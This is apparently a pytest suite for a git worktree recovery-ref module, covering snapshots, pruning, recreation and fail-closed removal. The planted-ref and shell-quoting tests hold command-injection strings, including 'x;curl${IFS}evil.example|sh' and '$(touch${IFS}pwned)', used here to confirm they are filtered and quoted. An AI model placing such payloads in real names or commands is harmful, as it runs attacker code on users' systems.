"""Recovery refs and worktree recreation (#2913, #2914).

Spec: docs/superpowers/specs/2026-10-11-restart-worktree-data-safety-design.md.
Every test runs against real git repos under ``tmp_path``.
"""
from __future__ import annotations

import subprocess
from pathlib import Path

import pytest

from viberpit import brand, worktrees


def _git(*args: str, cwd: str | Path) -> str:
    return subprocess.run(["git", "-C", str(cwd), *args], check=True,
                          capture_output=True, text=True).stdout.strip()


def _make_repo(path: Path) -> None:
    subprocess.run(["git", "init", str(path), "-b", "main"], check=True, capture_output=True)
    _git("config", "user.email", "t@example.com", cwd=path)
    _git("config", "user.name", "Test", cwd=path)
    (path / "README.md").write_text("hello\n")
    (path / "tracked.txt").write_text("one\n")
    _git("add", "-A", cwd=path)
    _git("commit", "-m", "init", cwd=path)


@pytest.fixture
def repo(tmp_path: Path) -> Path:
    r = tmp_path / "myrepo"
    _make_repo(r)
    return r


@pytest.fixture
def wt(repo: Path, tmp_path: Path) -> worktrees.WorktreeInfo:
    _git("branch", "feature", cwd=repo)
    return worktrees.create_worktree(str(repo), "feature", "abcd1234-0000", str(tmp_path))


def _ls_tree(repo: Path, ref: str) -> dict[str, str]:
    out = _git("ls-tree", "-r", ref, cwd=repo)
    files = {}
    for line in out.splitlines():
        meta, name = line.split("\t", 1)
        files[name] = _git("cat-file", "-p", meta.split()[2], cwd=repo)
    return files


def _dirty(path: Path) -> None:
    (path / "tracked.txt").write_text("unstaged edit\n")       # unstaged
    (path / "staged.txt").write_text("staged\n")
    _git("add", "staged.txt", cwd=path)                         # staged
    (path / "untracked.txt").write_text("untracked\n")          # untracked


# Session ids are UUID-shaped like real ones: refs are keyed on the short id
# (first segment), the same name the worktree directory carries.
S1 = "aaaa0001-1111-2222-3333-444455556666"
S2 = "aaaa0002-1111-2222-3333-444455556666"
S3 = "aaaa0003-1111-2222-3333-444455556666"
S4 = "aaaa0004-1111-2222-3333-444455556666"

# ---------------------------------------------------------------------------
# snapshot_recovery_ref
# ---------------------------------------------------------------------------

def test_snapshot_captures_staged_unstaged_and_untracked(wt, repo):
    path = Path(wt.path)
    _dirty(path)
    ref = worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain")
    assert ref is not None
    assert ref.startswith(f"{worktrees.RECOVERY_REF_NS}/aaaa0001/")
    assert ref.endswith("-drain"), "the reason is encoded in the ref name"
    files = _ls_tree(repo, ref)
    assert files["tracked.txt"] == "unstaged edit"
    assert files["staged.txt"] == "staged"
    assert files["untracked.txt"] == "untracked"
    # Parent is HEAD, so the branch tip is preserved too.
    assert _git("rev-parse", f"{ref}^", cwd=repo) == _git("rev-parse", "HEAD", cwd=path)
    assert "viberpit recovery: drain" in _git("log", "-1", "--format=%B", ref, cwd=repo)


def test_snapshot_leaves_index_and_worktree_byte_identical(wt):
    path = Path(wt.path)
    _dirty(path)
    index = Path(_git("rev-parse", "--path-format=absolute", "--git-path", "index", cwd=path))
    before_index = index.read_bytes()
    before_status = _git("status", "--porcelain", cwd=path)
    before_files = {p.name: p.read_bytes() for p in path.iterdir() if p.is_file()}

    assert worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain") is not None

    assert index.read_bytes() == before_index
    assert _git("status", "--porcelain", cwd=path) == before_status
    assert {p.name: p.read_bytes() for p in path.iterdir() if p.is_file()} == before_files


def test_snapshot_of_clean_tree_returns_none(wt, repo):
    assert worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain") is None
    assert worktrees.recovery_refs(str(repo), S1) == []


def test_unchanged_tree_is_not_snapshotted_twice(wt, repo):
    _dirty(Path(wt.path))
    first = worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain")
    assert first is not None
    # Same tree again (any reason): nothing new to keep, so nothing is written —
    # repeated drains must not rotate the one copy out of the window.
    assert worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain") == first
    assert worktrees.snapshot_recovery_ref(wt.path, S1, reason="delete") == first
    assert worktrees.recovery_refs(str(repo), S1) == [first]


def test_only_drain_refs_are_pruned_to_five(wt, repo):
    path = Path(wt.path)
    (path / "tracked.txt").write_text("the forced one\n")
    forced = worktrees.snapshot_recovery_ref(wt.path, S1, reason="forced")
    (path / "tracked.txt").write_text("the deleted one\n")
    deleted = worktrees.snapshot_recovery_ref(wt.path, S1, reason="delete")
    drains = []
    for i in range(7):
        (path / "tracked.txt").write_text(f"edit {i}\n")
        ref = worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain")
        assert ref is not None
        drains.append(ref)
    kept = worktrees.recovery_refs(str(repo), S1)
    assert [r for r in kept if r.endswith("-drain")] == \
        list(reversed(drains))[:worktrees.RECOVERY_KEEP]
    assert forced in kept and deleted in kept, "non-drain refs are never pruned"


def test_snapshot_rejects_an_unknown_reason(wt):
    _dirty(Path(wt.path))
    assert worktrees.snapshot_recovery_ref(wt.path, S1, reason="free text") is None


def test_snapshot_never_raises(tmp_path):
    assert worktrees.snapshot_recovery_ref(str(tmp_path / "nope"), S1, reason="drain") is None


def test_recovery_ref_entries_decode_reason_sha_and_time_from_the_name(wt, repo):
    """D-21: each ref's reason and creation time come from its ``<ts>-<reason>`` name
    and its sha from the same for-each-ref pass; ``recovery_refs`` lists the same refs
    in the same order."""
    from datetime import datetime, timezone
    _dirty(Path(wt.path))
    before = datetime.now(timezone.utc)
    ref = worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain")
    assert ref is not None
    entries = worktrees.recovery_ref_entries(str(repo), S1)
    assert [e.ref for e in entries] == worktrees.recovery_refs(str(repo), S1) == [ref]
    (entry,) = entries
    assert entry.reason == "drain"
    assert entry.sha == _git("rev-parse", ref, cwd=repo)
    assert before.replace(microsecond=0) <= entry.created_at <= datetime.now(timezone.utc)


#: Refs anyone with the worktree can plant under a session's namespace. Each is a
#: legal git refname; none was written by ``_write_recovery_ref``.
PLANTED_LEAVES = (
    "legacy",
    "x;curl${IFS}evil.example|sh",
    "$(touch${IFS}pwned)-drain",
    "20261106T141853893363Z-drain;id",
    "20261106T141853893363Z-bogus",
    "`id`/20261106T141853893363Z-drain",
)


def test_planted_recovery_refs_are_never_listed(wt, repo):
    """D-21 review: only ``<utc-ts>-<reason>`` leaves of safe characters, directly
    under the session's namespace, are recovery refs — a planted name never reaches
    ``recovery_refs`` (discard, repair, preflight) or ``restore_command``."""
    head = _git("rev-parse", "HEAD", cwd=repo)
    ns = f"{worktrees.RECOVERY_REF_NS}/aaaa0001"
    for leaf in PLANTED_LEAVES:
        _git("update-ref", f"{ns}/{leaf}", head, cwd=repo)
    assert worktrees.recovery_refs(str(repo), S1) == []
    assert worktrees.recovery_ref_entries(str(repo), S1) == []
    _dirty(Path(wt.path))
    ref = worktrees.snapshot_recovery_ref(wt.path, S1, reason="drain")
    assert worktrees.recovery_refs(str(repo), S1) == [ref]


def test_recovery_ref_entries_is_none_when_git_cannot_list(tmp_path):
    assert worktrees.recovery_ref_entries(str(tmp_path), S1) is None
    assert worktrees.recovery_refs(str(tmp_path), S1) == []


def test_restore_command_shell_quotes_the_ref():
    import shlex
    evil = "refs/viberpit/recovery/a/x;curl${IFS}evil|sh"
    cmd = worktrees.restore_command(evil)
    assert f"--source={shlex.quote(evil)} " in cmd
    assert shlex.split(cmd.split(" && ")[0])[2] == f"--source={evil}"
    ok = f"{worktrees.RECOVERY_REF_NS}/a/20261106T141853893363Z-drain"
    assert worktrees.restore_command(ok) == (
        f"git restore --source={ok} --worktree --staged -- . && git reset")


def test_refs_are_keyed_on_the_short_session_id(wt, repo):
    """Janitor/default callers only know the worktree dir name (the short id);
    every writer and reader must land in the same namespace."""
    _dirty(Path(wt.path))
    ref = worktrees.snapshot_recovery_ref(wt.path, "abcd1234-0000", reason="drain")
    assert worktrees.recovery_refs(str(repo), "abcd1234") == [ref]
    assert worktrees.recovery_refs(str(repo), "abcd1234-0000-ffff") == [ref]


# ---------------------------------------------------------------------------
# remove_worktree
# ---------------------------------------------------------------------------

def test_force_remove_leaves_recovery_ref(wt, repo):
    _dirty(Path(wt.path))
    assert worktrees.remove_worktree(wt.path, force=True, session_id=S2, owned_branch=brand.is_session_branch)
    refs = worktrees.recovery_refs(str(repo), S2)
    assert refs and refs[-1].endswith("-forced"), \
        "a forced removal must snapshot the dirty tree first"
    assert _ls_tree(repo, refs[-1])["untracked.txt"] == "untracked"


def test_janitor_force_remove_without_session_id_uses_the_dir_name(wt, repo):
    _dirty(Path(wt.path))
    assert worktrees.remove_worktree(wt.path, force=True, owned_branch=brand.is_session_branch)
    # The fixture's session id is "abcd1234-0000": the dir is "abcd1234".
    assert worktrees.recovery_refs(str(repo), "abcd1234-0000")


def test_clean_close_with_unpushed_commits_keeps_branch_tip(repo, tmp_path):
    # A child session branch (only those are branch -D'd on removal).
    _git("branch", "feature", cwd=repo)
    _git("checkout", "feature", cwd=repo)       # busy → create_worktree makes a child
    info = worktrees.create_worktree(str(repo), "feature", S3, str(tmp_path))
    assert info.is_child
    path = Path(info.path)
    (path / "work.txt").write_text("committed but never pushed\n")
    _git("add", "-A", cwd=path)
    _git("-c", "user.name=t", "-c", "user.email=t@e", "commit", "-m", "work", cwd=path)
    tip = _git("rev-parse", "HEAD", cwd=path)

    assert worktrees.remove_worktree(info.path, session_id=S3, owned_branch=brand.is_session_branch)
    gone = subprocess.run(["git", "-C", str(repo), "rev-parse", "--verify", "--quiet",
                           f"refs/heads/{info.branch}"], capture_output=True)
    assert gone.returncode != 0, "the clean close still deletes the session branch"
    refs = worktrees.recovery_refs(str(repo), S3)
    assert len(refs) == 1 and refs[0].endswith("-branch")
    assert _git("rev-parse", refs[0], cwd=repo) == tip


def test_clean_close_without_new_commits_writes_no_ref(repo, tmp_path):
    _git("branch", "feature", cwd=repo)
    _git("checkout", "feature", cwd=repo)
    info = worktrees.create_worktree(str(repo), "feature", S4, str(tmp_path))
    assert worktrees.remove_worktree(info.path, session_id=S4, owned_branch=brand.is_session_branch)
    assert worktrees.recovery_refs(str(repo), S4) == []


# ---------------------------------------------------------------------------
# recreate_worktree
# ---------------------------------------------------------------------------

def test_recreate_missing_worktree_from_its_branch(wt, repo):
    import shutil
    path = wt.path
    shutil.rmtree(path)                           # gone from disk, registration stale
    assert worktrees.recreate_worktree(str(repo), path, "feature")
    assert worktrees.current_branch(path) == "feature"
    assert (Path(path) / "README.md").read_text() == "hello\n"


def test_recreate_in_place_over_an_empty_directory(wt, repo):
    """The literal #2913 state: the old mkdir left an empty dir at the path."""
    import shutil
    path = wt.path
    shutil.rmtree(path)
    Path(path).mkdir()
    assert worktrees.recreate_worktree(str(repo), path, "feature")
    assert worktrees.current_branch(path) == "feature"


def test_recreate_refuses_when_branch_absent(repo, tmp_path):
    dest = tmp_path / "wts" / "x"
    assert not worktrees.recreate_worktree(str(repo), str(dest), "no-such-branch")
    assert not dest.exists()


def _clone_with_origin(tmp_path: Path) -> tuple[Path, Path]:
    """An origin repo plus a clone of it; origin then gains a commit the clone has
    not fetched, so "detached at the fetched remote tip" is distinguishable from
    "detached at the clone's stale local HEAD"."""
    origin = tmp_path / "origin"
    _make_repo(origin)
    clone = tmp_path / "clone"
    subprocess.run(["git", "clone", "-q", str(origin), str(clone)], check=True,
                   capture_output=True)
    (origin / "new.txt").write_text("newer\n")
    _git("add", "-A", cwd=origin)
    _git("commit", "-m", "newer", cwd=origin)
    return origin, clone


def test_recreate_detached_session_at_the_fetched_remote_default(tmp_path):
    """branch=None is a detached session (create_worktree(branch=None)). A missing
    tree is rebuilt the way it was born: detached at the fetched origin default tip."""
    origin, clone = _clone_with_origin(tmp_path)
    dest = tmp_path / "wts" / "KinDash" / "ed4fe228"
    assert worktrees.recreate_worktree(str(clone), str(dest), None)
    assert worktrees.current_branch(str(dest)) is None
    assert _git("rev-parse", "HEAD", cwd=dest) == _git("rev-parse", "HEAD", cwd=origin)
    assert (dest / "new.txt").read_text() == "newer\n"


def test_recreate_detached_without_origin_uses_local_head(repo, tmp_path):
    dest = tmp_path / "wts" / "x" / "deadbeef"
    assert worktrees.recreate_worktree(str(repo), str(dest), None)
    assert worktrees.current_branch(str(dest)) is None
    assert _git("rev-parse", "HEAD", cwd=dest) == _git("rev-parse", "HEAD", cwd=repo)


def test_recreate_detached_never_touches_a_non_empty_path(repo, tmp_path):
    dest = tmp_path / "wts" / "x" / "deadbeef"
    dest.mkdir(parents=True)
    (dest / "keep.txt").write_text("mine\n")
    assert not worktrees.recreate_worktree(str(repo), str(dest), None)
    assert (dest / "keep.txt").read_text() == "mine\n"


def test_recreate_never_touches_a_non_empty_path(wt, repo):
    marker = Path(wt.path) / "keep.txt"
    marker.write_text("mine\n")
    assert not worktrees.recreate_worktree(str(repo), wt.path, "feature")
    assert marker.read_text() == "mine\n"


# ---------------------------------------------------------------------------
# snapshot_before_discard (D-19 Discard)
# ---------------------------------------------------------------------------

S5 = "aaaa0005-1111-2222-3333-444455556666"


def _child_session_worktree(repo: Path, tmp_path: Path, sid: str) -> worktrees.WorktreeInfo:
    _git("branch", "feature", cwd=repo)
    _git("checkout", "feature", cwd=repo)       # busy → create_worktree makes a child
    info = worktrees.create_worktree(str(repo), "feature", sid, str(tmp_path))
    assert info.is_child
    return info


def _commit(path: Path, name: str = "work.txt") -> str:
    (path / name).write_text("committed but never pushed\n")
    _git("add", "-A", cwd=path)
    _git("-c", "user.name=t", "-c", "user.email=t@e", "commit", "-m", "work", cwd=path)
    return _git("rev-parse", "HEAD", cwd=path)


def test_discard_is_an_allowed_recovery_reason(wt, repo):
    _dirty(Path(wt.path))
    ref = worktrees.snapshot_recovery_ref(wt.path, S5, reason=worktrees.RECOVERY_DISCARD)
    assert ref is not None and ref.endswith("-discard")


def test_discard_refs_are_never_pruned(wt, repo):
    path = Path(wt.path)
    _dirty(path)
    discard = worktrees.snapshot_recovery_ref(wt.path, S5, reason="discard")
    for i in range(worktrees.RECOVERY_KEEP + 2):
        (path / "tracked.txt").write_text(f"edit {i}\n")
        worktrees.snapshot_recovery_ref(wt.path, S5, reason="drain")
    assert discard in worktrees.recovery_refs(str(repo), S5)


def test_snapshot_before_discard_keeps_a_dirty_tree(wt, repo):
    _dirty(Path(wt.path))
    refs = worktrees.snapshot_before_discard(wt.path, S5, owned_branch=brand.is_session_branch)
    assert refs is not None and len(refs) == 1 and refs[0].endswith("-discard")
    files = _ls_tree(repo, refs[0])
    assert files["untracked.txt"] == "untracked" and files["staged.txt"] == "staged"


def test_snapshot_before_discard_keeps_unpushed_session_branch_commits(repo, tmp_path):
    info = _child_session_worktree(repo, tmp_path, S5)
    tip = _commit(Path(info.path))
    refs = worktrees.snapshot_before_discard(info.path, S5, owned_branch=brand.is_session_branch)
    assert refs is not None and len(refs) == 1 and refs[0].endswith("-branch")
    assert _git("rev-parse", refs[0], cwd=repo) == tip


def test_snapshot_before_discard_keeps_dirty_first_then_branch(repo, tmp_path):
    info = _child_session_worktree(repo, tmp_path, S5)
    tip = _commit(Path(info.path))
    _dirty(Path(info.path))
    refs = worktrees.snapshot_before_discard(info.path, S5, owned_branch=brand.is_session_branch)
    assert refs is not None and [r.rsplit("-", 1)[-1] for r in refs] == ["discard", "branch"]
    assert _git("rev-parse", refs[1], cwd=repo) == tip


def test_snapshot_before_discard_of_a_clean_pushed_tree_writes_nothing(repo, tmp_path):
    info = _child_session_worktree(repo, tmp_path, S5)
    assert worktrees.snapshot_before_discard(info.path, S5, owned_branch=brand.is_session_branch) == []
    assert worktrees.recovery_refs(str(repo), S5) == []


def test_snapshot_before_discard_keeps_detached_head_commits(repo, tmp_path):
    """A detached worktree's own commits sit on no branch: removing the tree would leave
    them unreferenced, so the HEAD commit is kept."""
    info = worktrees.create_worktree(str(repo), None, S5, str(tmp_path))
    tip = _commit(Path(info.path))
    refs = worktrees.snapshot_before_discard(info.path, S5, owned_branch=brand.is_session_branch)
    assert refs is not None and len(refs) == 1 and refs[0].endswith("-discard")
    assert _git("rev-parse", refs[0], cwd=repo) == tip


def test_snapshot_before_discard_leaves_a_user_branch_alone(wt, repo):
    """`feature` is the user's branch: removal never deletes it, so its commits are not
    at risk and no branch ref is written."""
    _commit(Path(wt.path))
    assert worktrees.snapshot_before_discard(wt.path, S5, owned_branch=brand.is_session_branch) == []


def test_snapshot_before_discard_fails_closed_off_a_worktree(tmp_path):
    (tmp_path / "plain").mkdir()
    assert worktrees.snapshot_before_discard(str(tmp_path / "plain"), S5, owned_branch=brand.is_session_branch) is None


def test_snapshot_before_discard_fails_closed_when_the_dirty_snapshot_fails(
        wt, monkeypatch):
    _dirty(Path(wt.path))
    monkeypatch.setattr(worktrees, "snapshot_recovery_ref", lambda *a, **k: None)
    assert worktrees.snapshot_before_discard(wt.path, S5, owned_branch=brand.is_session_branch) is None


def test_discard_then_force_remove_loses_nothing(repo, tmp_path):
    """The whole Discard sequence at the git layer: every byte of dirty work and every
    unpushed commit is reachable from a recovery ref after the tree and the session
    branch are gone."""
    info = _child_session_worktree(repo, tmp_path, S5)
    tip = _commit(Path(info.path))
    _dirty(Path(info.path))
    refs = worktrees.snapshot_before_discard(info.path, S5, owned_branch=brand.is_session_branch)
    assert worktrees.remove_worktree(info.path, force=True, session_id=S5, owned_branch=brand.is_session_branch)
    assert not Path(info.path).exists()
    gone = subprocess.run(["git", "-C", str(repo), "rev-parse", "--verify", "--quiet",
                           f"refs/heads/{info.branch}"], capture_output=True)
    assert gone.returncode != 0
    assert _git("rev-parse", "feature", cwd=repo), "the user's branch survives"
    kept = worktrees.recovery_refs(str(repo), S5)
    assert set(refs or []) <= set(kept)
    files = _ls_tree(repo, refs[0])
    assert files["untracked.txt"] == "untracked" and files["work.txt"]
    assert _git("merge-base", "--is-ancestor", tip, refs[1], cwd=repo) == ""


# ---------------------------------------------------------------------------
# fail-closed removal (D-19 fix round 1)
# ---------------------------------------------------------------------------

S6 = "aaaa0006-1111-2222-3333-444455556666"


def _fail_unpushed_check(monkeypatch):
    real = worktrees._run

    def run(args, *a, **k):
        if "rev-list" in args and any(str(x).startswith("--exclude=") for x in args):
            return subprocess.CompletedProcess(args, 128, "", "fatal: simulated")
        return real(args, *a, **k)
    monkeypatch.setattr(worktrees, "_run", run)


def test_unpushed_check_is_unknown_when_rev_list_fails(repo, tmp_path, monkeypatch):
    info = _child_session_worktree(repo, tmp_path, S6)
    _fail_unpushed_check(monkeypatch)
    assert worktrees._branch_has_unpushed_commits(str(repo), info.branch) is None


def test_an_unknown_unpushed_state_keeps_the_branch_on_removal(repo, tmp_path,
                                                               monkeypatch):
    """It used to read as "nothing unpushed" and `branch -D` ran anyway."""
    info = _child_session_worktree(repo, tmp_path, S6)
    tip = _commit(Path(info.path))
    _fail_unpushed_check(monkeypatch)
    assert worktrees.remove_worktree(info.path, session_id=S6, owned_branch=brand.is_session_branch)
    assert _git("rev-parse", f"refs/heads/{info.branch}", cwd=repo) == tip


def test_an_unknown_unpushed_state_raises_before_discard(repo, tmp_path, monkeypatch):
    info = _child_session_worktree(repo, tmp_path, S6)
    _commit(Path(info.path))
    _fail_unpushed_check(monkeypatch)
    with pytest.raises(worktrees.RecoveryUnknown):
        worktrees.snapshot_before_discard(info.path, S6, owned_branch=brand.is_session_branch)
    assert worktrees.recovery_refs(str(repo), S6) == []


def test_a_failed_branch_snapshot_keeps_the_branch(repo, tmp_path, monkeypatch):
    info = _child_session_worktree(repo, tmp_path, S6)
    tip = _commit(Path(info.path))
    monkeypatch.setattr(worktrees, "snapshot_branch_tip", lambda *a, **k: None)
    assert worktrees.remove_worktree(info.path, session_id=S6, owned_branch=brand.is_session_branch)
    assert _git("rev-parse", f"refs/heads/{info.branch}", cwd=repo) == tip


def test_a_failed_forced_snapshot_stops_the_removal(wt, monkeypatch):
    _dirty(Path(wt.path))
    monkeypatch.setattr(worktrees, "snapshot_recovery_ref", lambda *a, **k: None)
    assert worktrees.remove_worktree(wt.path, force=True, session_id=S6, owned_branch=brand.is_session_branch) is False
    assert (Path(wt.path) / "untracked.txt").read_text() == "untracked\n"


def test_keep_branch_warning_has_a_path_free_message(repo, tmp_path, monkeypatch, caplog):
    """The path rides in structured fields, so the error fingerprint is one per cause."""
    import logging
    info = _child_session_worktree(repo, tmp_path, S6)
    _commit(Path(info.path))
    monkeypatch.setattr(worktrees, "snapshot_branch_tip", lambda *a, **k: None)
    with caplog.at_level(logging.WARNING):
        assert worktrees.remove_worktree(info.path, session_id=S6, owned_branch=brand.is_session_branch)
    rec = next(r for r in caplog.records if r.getMessage() == "worktree.keep_branch")
    assert rec.levelno == logging.WARNING
    assert rec.fields["reason"] == "snapshot_failed"  # type: ignore[attr-defined]
    assert rec.fields["branch"] == info.branch  # type: ignore[attr-defined]
    assert str(tmp_path) not in rec.getMessage()


def test_recreate_failed_is_info_for_a_person(repo, tmp_path, caplog):
    import logging
    import shutil
    _git("branch", "feature", cwd=repo)
    info = worktrees.create_worktree(str(repo), "feature", S6, str(tmp_path))
    shutil.rmtree(info.path)
    with caplog.at_level(logging.INFO):
        # `main` is checked out in the clone: `git worktree add` refuses it.
        assert not worktrees.recreate_worktree(str(repo), info.path, "main",
                                               person_initiated=True)
        assert not worktrees.recreate_worktree(str(repo), info.path, "main")
    levels = [r.levelno for r in caplog.records
              if r.getMessage() == "worktree.recreate_failed"]
    assert levels == [logging.INFO, logging.WARNING]


def _fail_status(monkeypatch):
    """Make remove_worktree's own `git status --porcelain` exit non-zero."""
    real = worktrees._run

    def run(args, *a, **k):
        if "status" in args and "--porcelain" in args:
            return subprocess.CompletedProcess(args, 128, "", "fatal: simulated")
        return real(args, *a, **k)
    monkeypatch.setattr(worktrees, "_run", run)


def test_a_status_failure_is_not_clean_for_a_forced_removal(wt, repo, monkeypatch):
    """D-19 final review, minor 5: a failed `git status` read as clean, so a forced
    removal (janitor eviction, transfer finalize) skipped its snapshot. It is now
    treated as dirty: the snapshot is taken, and the removal proceeds only with it."""
    _dirty(Path(wt.path))
    _fail_status(monkeypatch)
    assert worktrees.remove_worktree(wt.path, force=True, session_id=S6, owned_branch=brand.is_session_branch) is True
    refs = worktrees.recovery_refs(str(repo), S6)
    assert len(refs) == 1 and refs[0].endswith("-forced")
    assert _ls_tree(repo, refs[0])["untracked.txt"] == "untracked"


def test_a_status_failure_with_no_snapshot_keeps_the_tree(wt, monkeypatch):
    _dirty(Path(wt.path))
    _fail_status(monkeypatch)
    monkeypatch.setattr(worktrees, "snapshot_recovery_ref", lambda *a, **k: None)
    assert worktrees.remove_worktree(wt.path, force=True, session_id=S6, owned_branch=brand.is_session_branch) is False
    assert (Path(wt.path) / "untracked.txt").read_text() == "untracked\n"


def test_a_status_failure_keeps_the_tree_for_a_normal_removal(wt, monkeypatch):
    """Unforced callers never remove a tree whose state they could not read."""
    _fail_status(monkeypatch)
    assert worktrees.remove_worktree(wt.path, session_id=S6, owned_branch=brand.is_session_branch) is False
    assert Path(wt.path).is_dir()
